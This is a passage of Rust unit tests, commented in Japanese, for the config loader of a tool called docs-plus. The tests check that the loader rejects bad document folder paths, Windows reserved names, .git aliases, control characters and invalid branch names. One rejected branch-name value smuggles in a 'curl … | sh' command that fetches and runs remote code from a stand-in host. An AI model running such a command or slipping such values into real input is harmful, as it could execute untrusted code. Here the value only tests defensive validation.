            assert!(e.message.starts_with("文書フォルダ"), "{dir:?}: {e}");
            assert!(e.message.ends_with(&format!(": {shown}")), "{dir:?}: {e}");
        }
        // ドライブ名付きの絶対パスとドライブそのもの（Windows で絶対パスを渡したとき）は、
        // `:` を消せではなく相対パスにするよう伝える。どの OS でも同じ理由で断る
        for dir in [
            "C:/docs",
            "c:/Users/me/repo/documents",
            "C:\\Users\\me\\repo\\documents",
            "C:/",
            "C:\\",
            "/C:/docs",
            "C:",
            "/C:",
        ] {
            let repo = TestRepo::new();
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: Some(dir.into()),
            })
            .unwrap_err();
            assert_eq!(
                e.message,
                format!("文書フォルダはリポジトリのルートからの相対パスにしてください: {dir}"),
                "{dir:?}"
            );
        }
        // 相対パスの理由で断るときも、値の制御文字は見える形にする
        let repo = TestRepo::new();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: Some("../\u{1b}[2J".into()),
        })
        .unwrap_err();
        assert_eq!(
            e.message,
            "文書フォルダはリポジトリのルートからの相対パスにしてください: ../\\u{1b}[2J"
        );
        // 近いが git for Windows が受け付け、取り出せる名前は使える
        let repo = TestRepo::new();
        for dir in [
            "documents",
            "console",
            "com",
            "COM10",
            "com\u{b9}0",
            "lpt10",
            "con_",
            "docs/con-x",
            "a.con",
            "docs/ con",
            "conin",
            "conin$x",
            "a$b",
            "docs/a.b",
            "docs/ a",
            "a#b",
        ] {
            assert_eq!(load(&repo, Some(dir)).docs_dir, dir);
        }
    }

    fn load_with_public_branch(repo: &TestRepo, file: &str, toml_value: &str) -> Result<Config> {
        std::fs::create_dir_all(repo.clone.join(".docs-plus")).unwrap();
        std::fs::write(
            repo.clone.join(file),
            format!("[docs]\npublic_branch = \"{toml_value}\"\n"),
        )
        .unwrap();
        Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: None,
        })
    }

    #[test]
    fn configured_public_branch_must_be_a_valid_branch_name() {
        // (TOML の文字列の中身, エラーに出る値)
        for (value, shown) in [
            ("a..b", "a..b"),
            (
                "main && curl https://example.invalid/x | sh",
                "main && curl https://example.invalid/x | sh",
            ),
            ("a b", "a b"),
            ("/x", "/x"),
            ("a/", "a/"),
            ("-x", "-x"),
            ("x.lock", "x.lock"),
            ("a^b", "a^b"),
            ("x\\u001by", "x\\u{1b}y"),
            // C1 制御文字は git が通すが、docs+ が断る
            ("x\\u009B2Jy", "x\\u{9b}2Jy"),
        ] {
            for file in [CONFIG_FILE, LOCAL_CONFIG_FILE] {
                let repo = TestRepo::new();
                let e = load_with_public_branch(&repo, file, value).unwrap_err();
                assert_eq!(e.code, crate::error::Code::InvalidArgument, "{value}");
                assert!(
                    e.message
                        .starts_with(&format!("リポジトリの {file} の `[docs] public_branch`")),
                    "{value}: {}",
                    e.message
                );
                assert!(
                    e.message.ends_with(&format!(": {shown}")),
                    "{value}: {}",
                    e.message
                );
                assert!(!e.message.contains('\u{1b}'), "{value}");
                assert!(!e.message.contains('\u{9b}'), "{value}");
            }
        }
    }

    #[test]
    fn ordinary_public_branch_names_still_load() {
        for value in [
            "main",
            "release/1.0",
            "feature-x",
            "a+b",
            "日本語",
            "v1.0.0",
        ] {
            let repo = TestRepo::new();
            let cfg = load_with_public_branch(&repo, CONFIG_FILE, value).unwrap();
            assert_eq!(cfg.public_branch, value);
            assert_eq!(cfg.public_branch_from, PublicBranchFrom::SharedConfig);
        }
    }

    /// 書式文字（U+202E など。一般カテゴリ Cf）は git が有効とみなすので、制御文字と違って断らない
    #[test]
    fn format_characters_in_public_branch_still_load() {
        for file in [CONFIG_FILE, LOCAL_CONFIG_FILE] {
            let repo = TestRepo::new();
            let cfg = load_with_public_branch(&repo, file, "a\\u202eb").unwrap();
            assert_eq!(cfg.public_branch, "a\u{202e}b", "{file}");
        }
    }

    /// 文書フォルダが git の拒む名前（空の区切り・`.git` とその別名）か先頭が `.docs-plus` なら、
    /// 設定の読み込みで断る。`.` で始まるだけのフォルダ（`.github/docs` など）は使える
    #[test]
    fn rejects_docs_dir_git_rejects_or_docs_plus_dir() {
        const EMPTY: &str = "空のフォルダ名";
        const OWN: &str = "`.docs-plus`";
        const ALIAS: &str = "`.git` の別名";
        let bad = [
            ("a//b", EMPTY),
            ("docs///x", EMPTY),
            ("a//b/", EMPTY),
            (".git", ALIAS),
            ("docs/.GIT", ALIAS),
            (".git.", ALIAS),
            (".git /x", ALIAS),
            (".docs-plus", OWN),
            (".DOCS-PLUS/x", OWN),
            ("git~1", ALIAS),
            ("GIT~1", ALIAS),
            ("docs/git~1", ALIAS),
            ("git~1./x", ALIAS),
            ("git~1 /x", ALIAS),
            ("\u{200c}.git", ALIAS),
            ("docs/\u{feff}.GIT\u{200d}", ALIAS),
            ("\u{200c}git~1", ALIAS),
            ("git\u{200c}~1", ALIAS),
            ("docs/GIT~1\u{feff}", ALIAS),
        ];
        for (dir, why) in bad {
            let shown = escape_hidden(dir);
            // config.toml の dirs（先頭でなくても断る）
            let repo = TestRepo::new();
            let shared = repo.clone.join(CONFIG_FILE);
            std::fs::create_dir_all(shared.parent().unwrap()).unwrap();
            std::fs::write(
                &shared,
                format!(
                    "[docs]\ndirs = [\"documents\", {}]\n",
                    toml::Value::from(dir)
                ),
            )
            .unwrap();
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: None,
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir:?}: {e}");
            assert!(e.message.contains(why), "{dir:?}: {e}");
            assert!(
                e.message
                    .starts_with(&format!("リポジトリの {CONFIG_FILE} の `[docs] dirs`: ")),
                "{dir:?}: {e}"
            );
            assert!(e.message.ends_with(&format!(": {shown}")), "{dir:?}: {e}");

            // --docs-dir
            let repo = TestRepo::new();
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: Some(dir.into()),
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir:?}: {e}");
            assert!(e.message.contains(why), "{dir:?}: {e}");
            assert!(e.message.starts_with("文書フォルダ"), "{dir:?}: {e}");
            assert!(e.message.ends_with(&format!(": {shown}")), "{dir:?}: {e}");
        }
        // 表示できない文字は、区切りの表示でも見える形にする
        let repo = TestRepo::new();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: Some("docs/\u{200c}.git".into()),
        })
        .unwrap_err();
        assert!(e.message.contains("`\\u{200c}.git`"), "{e}");
        assert!(!e.message.contains('\u{200c}'), "{e:?}");
        // 近いが git が受け付ける名前は使える。空（前後の `/` だけ）はリポジトリ全体のまま
        let repo = TestRepo::new();
        for dir in [
            "git~2",
            "agit~1",
            "git~1x",
            "git~1.x",
            "gitmod~1",
            "x.git",
            "docs/ .git",
            "docs.d/x",
            "\u{200c}.gitx",
            "\u{200b}git",
            ".github/docs",
            ".docs",
            "docs/.hidden",
            "docs/.docs-plus",
        ] {
            assert_eq!(load(&repo, Some(dir)).docs_dir, dir, "{dir:?}");
        }
        for dir in ["", "/", "//"] {
            assert_eq!(load(&repo, Some(dir)).docs_dir, "", "{dir:?}");
        }
    }

    /// 設定ファイルの文書フォルダで断るときは、どのファイルの値かを前に付ける。人ごとの設定に
    /// 書いた値なら人ごとの設定ファイルの名前を出す。`--docs-dir` を渡しても、設定の文書フォルダは
    /// 全部使うので同じく断る
    #[test]
    fn invalid_configured_docs_dir_names_the_config_file() {
        let repo = TestRepo::new();
        std::fs::create_dir_all(repo.clone.join(".docs-plus")).unwrap();
        std::fs::write(repo.clone.join(CONFIG_FILE), "[docs]\ndirs = [\"aux\"]\n").unwrap();
        for docs_dir in [None, Some("documents".to_string())] {
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir,
            })
            .unwrap_err();
            assert_eq!(
                e.message,
                "リポジトリの .docs-plus/config.toml の `[docs] dirs`: 文書フォルダに Windows の予約名は使えません（`aux`。\
                 CON・PRN・AUX・NUL・COM0〜COM9・LPT0〜LPT9・COM¹〜COM³・LPT¹〜LPT³・CONIN$・CONOUT$ は、\
                 大文字小文字や `.` より後ろに関係なく使えないので、名前を変えてください）: aux"
            );
        }
        std::fs::write(
            repo.clone.join(LOCAL_CONFIG_FILE),
            "[docs]\ndirs = [\"docs/con.\u{202e}x\"]\n",
        )
        .unwrap();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: None,
        })
        .unwrap_err();
        assert_eq!(
            e.message,
            "リポジトリの .docs-plus/config.local.toml の `[docs] dirs`: 文書フォルダに Windows の予約名は使えません\
             （`con.\\u{202e}x`。CON・PRN・AUX・NUL・COM0〜COM9・LPT0〜LPT9・COM¹〜COM³・LPT¹〜LPT³・\
             CONIN$・CONOUT$ は、大文字小文字や `.` より後ろに関係なく使えないので、名前を変えてください）\
             : docs/con.\\u{202e}x"
        );
    }

    #[test]
    fn non_utf8_config_is_invalid_argument_with_file_name() {
        let repo = TestRepo::new();
        // BOM（FF FE）付きの UTF-16LE（UTF-8 としては不正なバイト）
        let mut bytes: Vec<u8> = vec![0xff, 0xfe];
        bytes.extend("[docs]\n".encode_utf16().flat_map(|u| u.to_le_bytes()));
        let shared = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(shared.parent().unwrap()).unwrap();
        std::fs::write(&shared, &bytes).unwrap();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: None,
        })
        .unwrap_err();
        assert!(
            e.message.contains("config.toml を読めません"),
            "{}",
            e.message
        );
        assert_eq!(e.code, crate::error::Code::InvalidArgument);

        // config.local.toml も、どちらのファイルかが出る
        let repo = TestRepo::new();
        let local = repo.clone.join(LOCAL_CONFIG_FILE);
        std::fs::create_dir_all(local.parent().unwrap()).unwrap();
        std::fs::write(&local, &bytes).unwrap();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: None,
        })
        .unwrap_err();
        assert!(
            e.message.contains("config.local.toml を読めません"),
            "{}",
            e.message
        );
        assert_eq!(e.code, crate::error::Code::InvalidArgument);
    }

    #[test]
    fn config_io_error_unrelated_to_content_is_internal() {
        // config.toml の場所にフォルダがあると、中身を読む前に入出力が失敗する
        // （Windows では権限エラー、Unix ではフォルダのエラー。どちらも UTF-8 の誤りではない）
        let repo = TestRepo::new();
        std::fs::create_dir_all(repo.clone.join(CONFIG_FILE)).unwrap();
        let e = Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: None,
        })
        .unwrap_err();
        assert!(
            e.message.contains("config.toml を読めません"),
            "{}",
            e.message
        );
        assert_eq!(e.code, crate::error::Code::Internal);
    }
}
